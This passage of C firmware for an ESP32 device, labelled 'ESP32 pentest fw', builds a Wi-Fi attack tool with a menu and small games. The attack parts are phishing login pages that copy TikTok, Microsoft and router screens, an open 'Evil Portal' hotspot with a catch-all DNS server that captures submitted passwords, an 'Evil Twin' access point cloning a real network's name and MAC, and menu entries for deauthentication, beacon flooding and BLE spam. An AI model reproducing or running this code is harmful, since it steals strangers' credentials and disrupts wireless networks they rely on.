"</style></head><body><div class=card><div class=logo><span>T</span><span>i</span><span>k</span><span>Tok</span></div>"
"<h1>Log in to TikTok</h1><form method=POST action=/creds><input name=user placeholder='Phone number, email, or username' required><input name=pass type=password placeholder='Password' required>"
"<button class=btn type=submit>Log in</button></form></div></body></html>";
static const char *page_microsoft =
"<!DOCTYPE html><html><head><meta name=viewport content='width=device-width,initial-scale=1'><title>Sign in to your account</title><style>"
"body{margin:0;font-family:'Segoe UI',Tahoma,Arial,sans-serif;background:#f2f2f2;display:flex;align-items:center;justify-content:center;min-height:100vh}"
".card{background:#fff;width:100%;max-width:440px;padding:44px;box-shadow:0 2px 6px rgba(0,0,0,0.2)}"
".logo{display:flex;gap:2px;margin-bottom:16px}.sq{width:13px;height:13px}"
".sq:nth-child(1){background:#f25022}.sq:nth-child(2){background:#7fba00}.sq:nth-child(3){background:#00a4ef}.sq:nth-child(4){background:#ffb900}"
"h1{font-size:24px;font-weight:600;margin:0 0 16px}input{width:100%;box-sizing:border-box;padding:8px 12px;border:1px solid #666;border-bottom:2px solid #0067b8;font-size:15px;margin-bottom:16px;outline:none}"
".btn{background:#0067b8;color:#fff;border:0;padding:8px 32px;font-size:15px;font-weight:600;}"
"</style></head><body><div class=card><div class=logo><div class=sq></div><div class=sq></div><div class=sq></div><div class=sq></div></div>"
"<h1>Sign in</h1><form method=POST action=/creds><input name=email type=email placeholder='Email, phone, or Skype' required><input name=pass type=password placeholder='Password' required>"
"<div style='text-align:right'><button class=btn type=submit>Next</button></div></form></div></body></html>";
static const char *page_router =
"<!DOCTYPE html><html><head><meta name=viewport content='width=device-width,initial-scale=1'><title>Router Login</title><style>"
"body{margin:0;font-family:Arial,sans-serif;background:linear-gradient(135deg,#1e3c72,#2a5298);min-height:100vh;display:flex;align-items:center;justify-content:center}"
".card{background:#fff;width:100%;max-width:340px;padding:32px;border-radius:8px;box-shadow:0 10px 30px rgba(0,0,0,0.3);text-align:center}"
".brand{font-size:20px;font-weight:700;color:#1e3c72;margin-bottom:20px}h1{font-size:18px;margin:0 0 24px;color:#333}"
"input{width:100%;box-sizing:border-box;padding:12px;border:1px solid #ccc;border-radius:4px;font-size:14px;margin-bottom:12px}"
".btn{width:100%;padding:12px;background:#1e3c72;color:#fff;border:0;border-radius:4px;font-size:14px;font-weight:600;}"
"</style></head><body><div class=card><div class=brand>Router Admin</div><h1>Login Required</h1><form method=POST action=/creds>"
"<input name=user placeholder='Username' value='admin' required><input name=pass type=password placeholder='Password' required><button class=btn type=submit>Login</button></form></div></body></html>";

static const char *ssid_presets[]={
    "Custom...",
    "School WiFi","Airport WiFi","Free WiFi","Hotel WiFi",
    "Coffee Shop WiFi","Guest Network","Library WiFi","Mall WiFi",
    "Restaurant WiFi","Public WiFi","Campus WiFi","Office Guest",
};
#define N_SSID_PRESETS 13
static char custom_ssid_buf[16]="MyWiFi";
static const char *page_names[]={"Google","Netflix","Yahoo","TikTok","Microsoft","Router"};
static const char *page_htmls[6];
#define N_PAGES 6
static int portal_page_idx=0;
static int chosen_ssid_idx=0;
static bool want_evil_twin=false;
static int chosen_page_idx=0;

#define MAX_CREDS 8
static char creds_buf[MAX_CREDS][128];
static volatile int  creds_count=0;
static httpd_handle_t http_server=NULL;
static void *portal_html_ptr=NULL;
static int   portal_html_len=0;

static esp_err_t portal_get_handler(httpd_req_t *req){
    httpd_resp_set_type(req,"text/html");
    httpd_resp_set_hdr(req,"Cache-Control","no-store");
    httpd_resp_send(req,(const char*)portal_html_ptr,portal_html_len);
    return ESP_OK;
}
static esp_err_t probe_redirect_handler(httpd_req_t *req){
    httpd_resp_set_status(req,"302 Found");
    httpd_resp_set_hdr(req,"Location","http://192.168.4.1/");
    httpd_resp_set_hdr(req,"Cache-Control","no-store");
    httpd_resp_send(req,"",0);
    return ESP_OK;
}
static esp_err_t gen204_handler(httpd_req_t *req){
    httpd_resp_set_status(req,"204 No Content");
    httpd_resp_send(req,"",0);
    return ESP_OK;
}
static esp_err_t creds_post_handler(httpd_req_t *req){
    char buf[200];
    int len=httpd_req_recv(req,buf,sizeof(buf)-1);
    if(len>0){
        buf[len]=0;
        int slot=creds_count%MAX_CREDS;
        snprintf(creds_buf[slot],sizeof(creds_buf[slot]),"%.127s",buf);
        creds_count++;
    }
    httpd_resp_set_status(req,"302 Found");
    httpd_resp_set_hdr(req,"Location","http://192.168.4.1/");
    httpd_resp_send(req,NULL,0);
    return ESP_OK;
}
static void dns_task(void *arg){
    int sock=socket(AF_INET,SOCK_DGRAM,IPPROTO_UDP);
    struct sockaddr_in sa={.sin_family=AF_INET,.sin_port=htons(53),.sin_addr.s_addr=INADDR_ANY};
    bind(sock,(struct sockaddr*)&sa,sizeof(sa));
    struct timeval tv={.tv_sec=0,.tv_usec=200000};
    setsockopt(sock,SOL_SOCKET,SO_RCVTIMEO,&tv,sizeof(tv));
    uint8_t pkt[512];
    struct sockaddr_in client;
    socklen_t clen=sizeof(client);
    while(dns_run){
        int n=recvfrom(sock,pkt,sizeof(pkt),0,(struct sockaddr*)&client,&clen);
        if(n<12) continue;
        uint8_t resp[512];
        memcpy(resp,pkt,n);
        resp[2]|=0x80; /* QR = response */
        resp[3]|=0x80; /* RA = recursion available */
        resp[6]=0; resp[7]=1; /* Answer count = 1 */
        
        int rlen=n;
        /* Add Answer Record: point to the question name, Type A, Class IN, TTL 60, IP 192.168.4.1 */
        resp[rlen++]=0xC0;resp[rlen++]=0x0C; /* Name pointer */
        resp[rlen++]=0x00;resp[rlen++]=0x01; /* Type A */
        resp[rlen++]=0x00;resp[rlen++]=0x01; /* Class IN */
        resp[rlen++]=0x00;resp[rlen++]=0x00;resp[rlen++]=0x00;resp[rlen++]=0x3C; /* TTL 60s */
        resp[rlen++]=0x00;resp[rlen++]=0x04; /* Data length */
        resp[rlen++]=192;resp[rlen++]=168;resp[rlen++]=4;resp[rlen++]=1; /* 192.168.4.1 */
        
        sendto(sock,resp,rlen,0,(struct sockaddr*)&client,clen);
    }
    close(sock);
    vTaskDelete(NULL);
}
static char evil_ssid[33]="FreeWiFi";
static void start_rogue_ap(int ap_idx){
    esp_wifi_set_promiscuous(false);
    if (!ap_netif) ap_netif = esp_netif_create_default_wifi_ap();
    
    esp_wifi_set_max_tx_power(84);
    esp_wifi_set_mode(WIFI_MODE_APSTA); 
    
    wifi_config_t apcfg={0};
    strncpy((char*)apcfg.ap.ssid, aps[ap_idx].ssid, 32);
    apcfg.ap.ssid_len = strlen(aps[ap_idx].ssid);
    apcfg.ap.authmode = WIFI_AUTH_OPEN; 
    apcfg.ap.max_connection = 4;
    apcfg.ap.channel = aps[ap_idx].ch;
    esp_wifi_set_config(WIFI_IF_AP,&apcfg);
    
    /* Exact MAC Clone */
    esp_wifi_set_mac(WIFI_IF_AP, aps[ap_idx].bssid);
    
    atk_mode = ATK_ROGUE_AP;
    atk_active = true;
}

static void start_evil_portal(const char *ssid){
    esp_wifi_set_promiscuous(false);
    if (!ap_netif) ap_netif = esp_netif_create_default_wifi_ap();
    esp_wifi_set_mode(WIFI_MODE_AP);
    wifi_config_t apcfg={0};
    strncpy((char*)apcfg.ap.ssid,ssid,32);
    apcfg.ap.ssid_len=strlen(ssid);
    apcfg.ap.authmode=WIFI_AUTH_OPEN;
    apcfg.ap.max_connection=4;
    apcfg.ap.channel=1;
    esp_wifi_set_config(WIFI_IF_AP,&apcfg);
    {
        esp_netif_dns_info_t dns;
        dns.ip.type = ESP_IPADDR_TYPE_V4;
        dns.ip.u_addr.ip4.addr = esp_ip4addr_aton("192.168.4.1");
        esp_netif_set_dns_info(ap_netif, ESP_NETIF_DNS_MAIN, &dns);
        uint8_t dhcps_offer_dns = 1;
        esp_netif_dhcps_option(ap_netif, ESP_NETIF_OP_SET, ESP_NETIF_DOMAIN_NAME_SERVER, &dhcps_offer_dns, sizeof(dhcps_offer_dns));
    }
    esp_netif_dhcps_start(ap_netif);
    portal_html_ptr=(void*)page_htmls[portal_page_idx];
    portal_html_len=strlen((const char*)portal_html_ptr);
    httpd_config_t hcfg=HTTPD_DEFAULT_CONFIG();
    hcfg.lru_purge_enable=true;
    if(httpd_start(&http_server,&hcfg)==ESP_OK){
        httpd_uri_t root={.uri="/",.method=HTTP_GET,.handler=portal_get_handler};
        httpd_uri_t cred={.uri="/creds",.method=HTTP_POST,.handler=creds_post_handler};
        httpd_uri_t gen204={.uri="/generate_204",.method=HTTP_GET,.handler=gen204_handler};
        httpd_uri_t hotspot={.uri="/hotspot-detect.html",.method=HTTP_GET,.handler=probe_redirect_handler};
        httpd_uri_t ncsi={.uri="/ncsi.txt",.method=HTTP_GET,.handler=probe_redirect_handler};
        httpd_uri_t redir={.uri="/redirect",.method=HTTP_GET,.handler=probe_redirect_handler};
        httpd_register_uri_handler(http_server,&root);
        httpd_register_uri_handler(http_server,&cred);
        httpd_register_uri_handler(http_server,&gen204);
        httpd_register_uri_handler(http_server,&hotspot);
        httpd_register_uri_handler(http_server,&ncsi);
        httpd_register_uri_handler(http_server,&redir);
    }
    dns_run=true;
    xTaskCreate(dns_task,"dns",4096,NULL,3,&dns_h);
}
static void stop_evil_portal(void){
    dns_run=false;
    if(dns_h){ vTaskDelay(pdMS_TO_TICKS(300)); dns_h=NULL; }
    if(http_server){httpd_stop(http_server);http_server=NULL;}
    if (ap_netif) esp_netif_dhcps_stop(ap_netif);
    
    esp_wifi_set_promiscuous(false);
    esp_wifi_set_mode(WIFI_MODE_STA);
    vTaskDelay(pdMS_TO_TICKS(100));
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(promisc_rx);
}

static const char *ap_names[MAX_APS];
static char ap_name_buf[MAX_APS][20];
static const char *client_names[MAX_CLIENTS];
static char client_name_buf[MAX_CLIENTS][20];

static void rebuild_ap_names(void){
    for(int i=0;i<ap_count;i++){
        snprintf(ap_name_buf[i],sizeof(ap_name_buf[i]),"%.18s",aps[i].ssid);
        ap_names[i]=ap_name_buf[i];
    }
}
static void rebuild_client_names(void){
    for(int i=0;i<client_count;i++){
        const char *n=oui_name(clients[i].mac);
        if(n) snprintf(client_name_buf[i],sizeof(client_name_buf[i]),"%s",n);
        else  snprintf(client_name_buf[i],sizeof(client_name_buf[i]),"%02x:%02x:%02x",clients[i].mac[3],clients[i].mac[4],clients[i].mac[5]);
        client_names[i]=client_name_buf[i];
    }
}
static void do_scan(void){
    wifi_scan_config_t cfg={.ssid=NULL,.bssid=NULL,.channel=0,.show_hidden=true};
    esp_wifi_scan_start(&cfg,true);
    uint16_t n=MAX_APS;
    wifi_ap_record_t rec[MAX_APS];
    esp_wifi_scan_get_ap_records(&n,rec);
    xSemaphoreTake(wifi_mtx,portMAX_DELAY);
    ap_count=(int)n;
    for(int i=0;i<ap_count;i++){
        memcpy(aps[i].ssid,rec[i].ssid,SSID_LEN);
        memcpy(aps[i].bssid,rec[i].bssid,6);
        aps[i].ch=rec[i].primary;aps[i].rssi=rec[i].rssi;aps[i].authmode=rec[i].authmode;
        if(rec[i].authmode==WIFI_AUTH_WPA3_PSK||rec[i].authmode==WIFI_AUTH_WPA3_ENT_192) aps[i].pmf=2;
        else if(rec[i].authmode==WIFI_AUTH_WPA2_WPA3_PSK) aps[i].pmf=1;
        else aps[i].pmf=0;
    }
    xSemaphoreGive(wifi_mtx);
    rebuild_ap_names();
}
typedef struct { uint8_t src[6]; int8_t rssi; } snif_t;
static volatile int snif_count=0;
static snif_t snif_buf[64];
static void snif_cb(void *buf, wifi_promiscuous_pkt_type_t type){
    if(type!=WIFI_PKT_DATA && type!=WIFI_PKT_MGMT) return;
    wifi_promiscuous_pkt_t *p=(wifi_promiscuous_pkt_t*)buf;
    uint8_t *f=p->payload;
    if(p->rx_ctrl.sig_len<24) return;
    if(memcmp(f+10,aps[atk_ap].bssid,6)==0) return;
    if(f[10]&0x01) return; 
    for(int i=0;i<snif_count;i++)
        if(memcmp(snif_buf[i].src,f+10,6)==0) return;
    if(snif_count<64){
        memcpy(snif_buf[snif_count].src,f+10,6);
        snif_buf[snif_count].rssi=p->rx_ctrl.rssi;
        snif_count++;
    }
}

typedef enum { JOB_NONE=0, JOB_SCAN, JOB_START_AP, JOB_STOP_AP, JOB_SNIFF, JOB_ADV_SCAN } job_t;
static volatile job_t job_req=JOB_NONE;
static volatile bool  job_done=false;
static void bg_task(void *arg){
    while(1){
        if(job_req==JOB_NONE){ vTaskDelay(pdMS_TO_TICKS(5)); continue; }
        job_t j=job_req; job_req=JOB_NONE;
        if(j==JOB_SCAN) do_scan();
        else if(j==JOB_START_AP) start_evil_portal(evil_ssid);
        else if(j==JOB_STOP_AP) stop_evil_portal();
        else if(j==JOB_ADV_SCAN){
            snif_count=0;
            esp_wifi_set_promiscuous(true);
            esp_wifi_set_promiscuous_rx_cb(snif_cb);
            esp_wifi_set_channel(aps[atk_ap].ch,WIFI_SECOND_CHAN_NONE);
            vTaskDelay(pdMS_TO_TICKS(3000));
            esp_wifi_set_promiscuous_rx_cb(promisc_rx);
            client_count=0;
            for(int i=0;i<snif_count && i<MAX_CLIENTS;i++){
                memcpy(clients[i].mac,snif_buf[i].src,6);
                clients[i].rssi=snif_buf[i].rssi;
                client_count++;
            }
            rebuild_client_names();
        }
        else if(j==JOB_SNIFF){
            snif_count=0;
            esp_wifi_set_promiscuous(true);
            esp_wifi_set_promiscuous_rx_cb(snif_cb);
            esp_wifi_set_channel(aps[atk_ap].ch,WIFI_SECOND_CHAN_NONE);
            vTaskDelay(pdMS_TO_TICKS(4000));
            esp_wifi_set_promiscuous_rx_cb(promisc_rx);
            client_count=0;
            for(int i=0;i<snif_count && i<MAX_CLIENTS;i++){
                memcpy(clients[i].mac,snif_buf[i].src,6);
                clients[i].rssi=snif_buf[i].rssi;
                client_count++;
            }
            rebuild_client_names();
        }
        job_done=true;
    }
}

typedef enum {
    SCR_HOME, SCR_DEAUTH_MENU, SCR_SCAN, SCR_AP_LIST, SCR_CLIENT_SCAN,
    SCR_CLIENT_LIST, SCR_DEAUTH_RUN, SCR_BEACON_RUN,
    SCR_EVIL_MENU, SCR_EVIL_SSID, SCR_EVIL_SSID_CUSTOM, SCR_EVIL_PAGE, SCR_EVIL_START, SCR_EVIL_RUN, SCR_EVIL_VIEW, SCR_EVIL_RESET, SCR_ROGUE_RUN,
    SCR_TOOLS_MENU, SCR_TOOLS_AP_INFO, SCR_TOOLS_ADV_SCAN,
    SCR_WIFI_MENU,
    SCR_BLE_MENU, SCR_BLE_PICK_OS, SCR_BLE_SPAM_RUN,
    SCR_GAMES_MENU, SCR_GAME_SNAKE, SCR_GAME_PONG, SCR_GAME_BREAKOUT, SCR_GAME_FLAPPY,
    SCR_ABOUT,
} scr_t;

static scr_t scr=SCR_HOME;
static const char *home_items[]={"WiFi","BLE","Games","About"};
#define HOME_N 4
static const char *wifi_items[]={"Deauth","Scan Tools","Beacon Flood","Evil Portal","< Back"};
#define WIFI_N 5
static const char *games_items[]={"Snake","Pong","Breakout","Flappy","< Back"};
#define GAMES_N 5
static const char *ble_items[]={"BadBLE","< Back"};
#define BLE_N 2
static const char *ble_os_items[]={"iOS","Android","< Back"};
#define BLE_OS_N 3
static int ble_target_os=0;
static const char *deauth_items[]={"Deauth AP","Deauth Client","Deauth All","Adv Deauth","< Back"};
#define DEAUTH_N 5
static const char *evil_items[]={"Pick SSID","Pick Page","Start Portal","View Creds","Reset Creds","Evil Twin","< Back"};
#define EVIL_N 7

static const char *tools_items[]={"AP Info","Advanced Scan"};
#define TOOLS_N 2

static int pending_action=0;   
static int pending_deauth=0;
static int pending_evil=0;

static TickType_t last_btn[3]={0};
static TickType_t last_repeat[3]={0};
static bool btn_was_down[3]={0};
static bool btn(gpio_num_t pin,int i){
    bool down = !gpio_get_level(pin);
    TickType_t n = xTaskGetTickCount();
    bool pressed = false;
    if(down && !btn_was_down[i]){
        pressed = true;
        last_btn[i] = n;
        last_repeat[i] = n;
    } else if(down && btn_was_down[i]){
        if((n-last_btn[i])>pdMS_TO_TICKS(200) && (n-last_repeat[i])>pdMS_TO_TICKS(40)){
            pressed = true;
            last_repeat[i] = n;
        }
    }
    btn_was_down[i] = down;
    return pressed;
}
static void titlebar(const char *t){ostr_si(2,0,t,1,false);}


/* mini OUI → vendor table */
static const struct { uint8_t oui[3]; const char *name; } oui_tbl[]={
    {{0x00,0x0C,0xE7},"Cisco"},
    {{0xAC,0x67,0x5D},"Apple"},
    {{0x3C,0x06,0x30},"Apple"},
    {{0xF0,0xDB,0xE2},"Apple"},
    {{0x00,0x50,0xF2},"Microsoft"},
    {{0xB8,0x27,0xEB},"RPi"},
    {{0xDC,0xA6,0x32},"RPi"},
    {{0x00,0x11,0x22},"Samsung"},
    {{0x8C,0xBE,0xBE},"Samsung"},
    {{0x40,0x4E,0x36},"Huawei"},
    {{0x00,0x1A,0x11},"Google"},
    {{0xF4,0xF5,0xDB},"Google"},
    {{0x00,0x17,0xC8},"Xiaomi"},
    {{0xF8,0xA4,0x5F},"OnePlus"},
    {{0x00,0x26,0xB9},"Sony"},
    {{0x00,0x19,0xDB},"Sony"},
};
static const char *oui_lookup(const uint8_t *mac){
    for(int i=0;i<(int)(sizeof(oui_tbl)/sizeof(oui_tbl[0]));i++){
        if(oui_tbl[i].oui[0]==mac[0]&&oui_tbl[i].oui[1]==mac[1]&&oui_tbl[i].oui[2]==mac[2])
            return oui_tbl[i].name;
    }
    return NULL;
}

static void draw_splash(void){
    /* ns-net boot logo — big centered text + scan lines */
    for(int y=0;y<64;y+=4) for(int x=0;x<128;x++) opx(x,y,1);
    ostr_si(14,20,"ns-net",2,false);
    ostr_si(10,42,"ESP32 pentest fw",1,false);
    oled_flush();
    vTaskDelay(pdMS_TO_TICKS(200));
    /* wipe left-to-right */
    for(int x=0;x<128;x+=4){
        for(int y=0;y<64;y++) for(int xx=x;xx<x+4&&xx<128;xx++) opx(xx,y,0);
        oled_flush();
        vTaskDelay(pdMS_TO_TICKS(8));
    }
}
static void ui_task(void *arg){
    mat_init();
    TickType_t last_input=xTaskGetTickCount();
    bool idle_on=false;
    uint32_t last_mat=0;
    uint32_t last_flush=0;

    while(1){
        bool up =btn(BTN_UP,  2);
        bool dn =btn(BTN_DOWN,0);
        bool sel=btn(BTN_SEL, 1);
        bool any_btn = up||dn||sel;
        uint32_t now=(uint32_t)(xTaskGetTickCount()*portTICK_PERIOD_MS);
        if(any_btn) last_input=xTaskGetTickCount();

        float target=(float)sel_idx;
        if(!anim_active || target != anim_to){
            anim_from = sel_anim;
            anim_to = target;
            anim_start_ms = now;
            anim_active = true;
        }
        if(anim_active){
            float t = (float)(now - anim_start_ms) / (float)ANIM_DURATION_MS;
            if(t >= 1.0f){
                sel_anim = anim_to;
                anim_active = false;
            } else {
                float c1 = 1.70158f;
                float c3 = c1 + 1.0f;
                float u = t - 1.0f;
                float ease = 1.0f + c3 * u * u * u + c1 * u * u;
                sel_anim = anim_from + (anim_to - anim_from) * ease;
            }
        }

        bool want_idle = (scr==SCR_HOME) && ((now-last_input*portTICK_PERIOD_MS)>IDLE_MS);
        if(want_idle && !idle_on){ idle_on=true; mat_init(); last_mat=0; }
        else if(!want_idle) idle_on=false;

        oled_clear();

        if(idle_on){
            mat_draw();
            if(now-last_mat > 80){ mat_step(); last_mat=now; }
            oled_flush();
            vTaskDelay(pdMS_TO_TICKS(15));
            continue;
        }

        switch(scr){
        case SCR_HOME:
            draw_wheel(home_items,HOME_N,"ns-net");
            if(up){ if(sel_idx>0) sel_idx--; else sel_idx=HOME_N-1; }
            if(dn){ if(sel_idx<HOME_N-1) sel_idx++; else sel_idx=0; }
            if(sel){
                pending_action=sel_idx;
                sel_idx=0; sel_anim=0; anim_active=false;
                if(pending_action==0){
                    scr=SCR_WIFI_MENU;
                } else if(pending_action==1){
                    scr=SCR_BLE_MENU;
                } else if(pending_action==2){
                    scr=SCR_GAMES_MENU;
                } else if(pending_action==3){
                    scr=SCR_ABOUT;
                }
            }
            break;

        case SCR_WIFI_MENU:
            draw_wheel(wifi_items,WIFI_N,"WiFi");
            if(up){ if(sel_idx>0) sel_idx--; else sel_idx=WIFI_N-1; }
            if(dn){ if(sel_idx<WIFI_N-1) sel_idx++; else sel_idx=0; }
            if(sel){
                pending_action=sel_idx;
                sel_idx=0; sel_anim=0; anim_active=false;
                if(pending_action==0) scr=SCR_DEAUTH_MENU;
                else if(pending_action==1) scr=SCR_TOOLS_MENU;
                else if(pending_action==2){ atk_sent=0; beacon_idx=0; atk_mode=ATK_BEACON_SPAM; atk_active=true; scr=SCR_BEACON_RUN; }
                else if(pending_action==3) scr=SCR_EVIL_MENU;
                else if(pending_action==4){ scr=SCR_HOME; sel_idx=0; sel_anim=0; anim_active=false; } /* Back */
            }
            /* Back is last item */
            if(sel && pending_action==WIFI_N-1){ scr=SCR_HOME; sel_idx=0; sel_anim=0; anim_active=false; }
            break;

        case SCR_BLE_MENU:
            draw_list(ble_items,BLE_N,"BLE");
            if(up){ if(sel_idx>0) sel_idx--; else sel_idx=BLE_N-1; }
            if(dn){ if(sel_idx<BLE_N-1) sel_idx++; else sel_idx=0; }
            if(sel){
                if(sel_idx==0){ scr=SCR_BLE_PICK_OS; sel_idx=0; sel_anim=0; anim_active=false; }
                else { scr=SCR_HOME; sel_idx=0; sel_anim=0; anim_active=false; }
            }
            break;

        case SCR_BLE_PICK_OS:
            draw_list(ble_os_items,BLE_OS_N,"Target OS");
            if(up){ if(sel_idx>0) sel_idx--; else sel_idx=BLE_OS_N-1; }
            if(dn){ if(sel_idx<BLE_OS_N-1) sel_idx++; else sel_idx=0; }
            if(sel){
                if(sel_idx==BLE_OS_N-1){ scr=SCR_BLE_MENU; sel_idx=0; sel_anim=0; anim_active=false; }
                else {
                    ble_target_os=sel_idx;
                    start_ble_spam();
                    scr=SCR_BLE_SPAM_RUN; sel_idx=0; sel_anim=0; anim_active=false;
                }
            }
            break;

        case SCR_BLE_SPAM_RUN:{
            static uint32_t pulse_last=0;
            static int pulse_r=0;
            if(now-pulse_last>60){ pulse_last=now; pulse_r=(pulse_r+1)%16; }

            ostr_si(2,0,ble_target_os==0?"BadBLE: iOS":"BadBLE: Android",1,false);
            char cbuf[16]; snprintf(cbuf,sizeof(cbuf),"#%lu",(unsigned long)ble_pkt_count);
            ostr_si(128-strlen(cbuf)*6-2,0,cbuf,1,false);

            int cx=64, cy=30;
            for(int i=0;i<3;i++){
                int rad = ((pulse_r + i*5) % 14) + 3;
                int steps=24;
                for(int a=0;a<steps;a++){
                    float ang = (2.0f*3.14159f*a)/steps;
                    int x = cx + (int)(rad*cosf(ang));
                    int y = cy + (int)(rad*0.5f*sinf(ang));
                    if(x>=0&&x<128&&y>=10&&y<50) opx(x,y,1);
                }
            }
            opx(cx,cy-5,1);opx(cx,cy-4,1);opx(cx,cy-3,1);opx(cx,cy-2,1);
            opx(cx,cy-1,1);opx(cx,cy,1);opx(cx,cy+1,1);opx(cx,cy+2,1);
            opx(cx,cy+3,1);opx(cx,cy+4,1);opx(cx,cy+5,1);
            opx(cx+1,cy-4,1);opx(cx+2,cy-3,1);opx(cx+1,cy-2,1);opx(cx-1,cy-1,1);
            opx(cx+1,cy+1,1);opx(cx+2,cy+2,1);opx(cx+1,cy+3,1);opx(cx-1,cy+4,1);

            ostr_si(4,56,"OK = stop",1,false);
            if(sel){ stop_ble_spam(); scr=SCR_HOME; sel_idx=0; sel_anim=0; anim_active=false; }
            break;
        }

        case SCR_ABOUT:
            titlebar("About");
            ostr_si(2,12,"ns-net v0.8",1,false);
            ostr_si(2,22,"ESP32-C3 pentest",1,false);
            ostr_si(2,32,"github.com/fsrvr",1,false);
            ostr_si(2,42,"MIT License",1,false);
            ostr_si(2,52,"OK = back",1,false);
            if(sel){ scr=SCR_HOME; sel_idx=0; sel_anim=0; anim_active=false; }
            break;

        case SCR_GAMES_MENU:
            draw_wheel(games_items,GAMES_N,"Games");
            if(up){ if(sel_idx>0) sel_idx--; else sel_idx=GAMES_N-1; }
            if(dn){ if(sel_idx<GAMES_N-1) sel_idx++; else sel_idx=0; }
            if(sel){
                int gi=sel_idx; sel_idx=0; sel_anim=0; anim_active=false;
                if(gi==0) scr=SCR_GAME_SNAKE;
                else if(gi==1) scr=SCR_GAME_PONG;
                else if(gi==2) scr=SCR_GAME_BREAKOUT;
                else if(gi==3) scr=SCR_GAME_FLAPPY;
                else { scr=SCR_HOME; }
            }
            break;

        case SCR_GAME_SNAKE:{
            /* Controls: UP=turn left  DN=turn right  SEL=quit
               Snake always moves forward — you just steer */
            /* dirs: 0=up 1=right 2=down 3=left */
            static int sx[64],sy[64];
            static int slen=0,sdir=0,snextdir=0;
            static int sfoodx=0,sfoody=0,sdead=0,sscore=0;
            static uint32_t slast=0;
            static bool sstarted=false;

            /* exit */
            if(sel){ slen=0; sstarted=false; scr=SCR_GAMES_MENU; sel_idx=0; sel_anim=0; anim_active=false; break; }

            /* init / restart */
            if(slen==0){
                for(int i=0;i<5;i++){sx[i]=64-i*4;sy[i]=32;}
                slen=5; sdir=1; snextdir=1; sdead=0; sscore=0; sstarted=false;
                sfoodx=20+(esp_random()%90);
                sfoody=14+(esp_random()%38);
                slast=now;
            }

            /* turn left/right relative to heading */
            if(up)  snextdir=(sdir+3)%4; /* turn left */
            if(dn)  snextdir=(sdir+1)%4; /* turn right */

            /* start screen */
            if(!sstarted){
                ostr_si(44,0,"SNAKE",1,false);
                for(int i=0;i<slen;i++) orect(sx[i],sy[i],3,3,1);
                orect(sfoodx,sfoody,3,3,1);
                for(int y=0;y<64;y++){opx(0,y,1);opx(127,y,1);}
                opx(0,0,1);opx(127,0,1);opx(0,63,1);opx(127,63,1);
                ostr_si(18,18,"UP  = turn left",1,false);
                ostr_si(18,28,"DN  = turn right",1,false);
                ostr_si(18,38,"OK  = quit",1,false);
                ostr_si(14,52,"press UP/DN to start",1,false);
                if(up||dn) sstarted=true;
                break;
            }

            if(sdead){
                /* draw frozen snake */
                for(int y=0;y<64;y++){opx(0,y,1);opx(127,y,1);}
                for(int i=0;i<slen;i++) orect(sx[i],sy[i],3,3,1);
                /* centered overlay */
                orect(20,16,88,32,0);
                orect(20,16,88,1,1); orect(20,47,88,1,1);
                orect(20,16,1,32,1); orect(107,16,1,32,1);
                ostr_si(28,20,"  GAME OVER  ",1,false);
                char sb[16];snprintf(sb,sizeof(sb),"Score: %d",sscore);
                ostr_si(36,30,sb,1,false);
                ostr_si(22,40,"UP=retry OK=quit",1,false);
                if(up){slen=0;sstarted=false;}
                break;
            }

            /* step */
            uint32_t speed=(sscore<5)?160u:(sscore<10)?130u:(sscore<20)?100u:70u;
            if(now-slast>speed){
                slast=now;
                sdir=snextdir;
                int nx=sx[0],ny=sy[0];
                if(sdir==0)      ny-=3;
                else if(sdir==1) nx+=3;
                else if(sdir==2) ny+=3;
                else             nx-=3;
                /* wall death */
                if(nx<2||nx>122||ny<12||ny>60){sdead=1;}
                else{
                    for(int i=1;i<slen;i++){
                        if(abs(sx[i]-nx)<3&&abs(sy[i]-ny)<3){sdead=1;break;}
                    }
                }
                if(!sdead){
                    if(abs(nx-sfoodx)<4&&abs(ny-sfoody)<4){
                        sscore++;
                        if(slen<63) slen++;
                        sfoodx=4+(esp_random()%116);
                        sfoody=13+(esp_random()%40);
                    }
                    for(int i=slen-1;i>0;i--){sx[i]=sx[i-1];sy[i]=sy[i-1];}
                    sx[0]=nx;sy[0]=ny;
                }
            }

            /* draw */
            char sh[16];snprintf(sh,sizeof(sh),"SNAKE %d",sscore);
            ostr_si(34,0,sh,1,false);
            for(int y=0;y<64;y++){opx(0,y,1);opx(127,y,1);}
            opx(0,0,1);opx(127,0,1);opx(0,63,1);opx(127,63,1);
            /* food: solid dot with halo */
            opx(sfoodx+1,sfoody,1);opx(sfoodx,sfoody+1,1);
            opx(sfoodx+2,sfoody+1,1);opx(sfoodx+1,sfoody+2,1);
            opx(sfoodx+1,sfoody+1,1);
            /* snake: solid head, dithered body */
            for(int i=0;i<slen;i++){
                if(i==0){
                    orect(sx[i],sy[i],4,4,1);
                } else if((i&1)==0){
                    orect(sx[i],sy[i],3,3,1);
                } else {
                    opx(sx[i],sy[i],1);
                    opx(sx[i]+2,sy[i],1);
                    opx(sx[i]+1,sy[i]+1,1);
                    opx(sx[i],sy[i]+2,1);
                    opx(sx[i]+2,sy[i]+2,1);
                }
            }
            break;
        }

        case SCR_GAME_PONG:{
            static int ppy=24,apy=24;
            static int bx=64,by=36,bvx=2,bvy=1;
            static int pscore=0,ascore=0;
            static uint32_t plast=0;
            static bool pinit=false;
            #define PPAD 14
            #define PTOP 10
            #define PBOT 63

            if(!pinit){
                ppy=24;apy=24;bx=64;by=36;
                bvx=2;bvy=1;pscore=0;ascore=0;
                pinit=true;plast=now;
            }

            /* exit */
            if(sel){ pinit=false; scr=SCR_GAMES_MENU; sel_idx=0; sel_anim=0; anim_active=false; break; }

            /* player paddle */
            if(up && ppy>PTOP+2) ppy-=5;
            if(dn && ppy<PBOT-PPAD-2) ppy+=5;

            /* physics step every 20ms */
            if(now-plast>14){
                plast=now;
                bx+=bvx; by+=bvy;

                /* top/bottom */
                if(by<=PTOP+1){ by=PTOP+1; bvy=-bvy; }
                if(by>=PBOT-2){ by=PBOT-2; bvy=-bvy; }

                /* player paddle x=4 */
                if(bvx<0 && bx<=7 && by>=ppy && by<=ppy+PPAD){
                    bvx=2+(pscore/3); bvy+=((by-(ppy+PPAD/2))>0)?1:-1;
                    if(bvy>3){bvy=3;} if(bvy<-3){bvy=-3;}
                    bx=8;
                }

                /* ai paddle x=119 — gets faster with score */
                int aispeed=2+(ascore/2); if(aispeed>4) aispeed=4;
                if(apy+PPAD/2 < by) apy+=aispeed;
                else if(apy+PPAD/2 > by) apy-=aispeed;
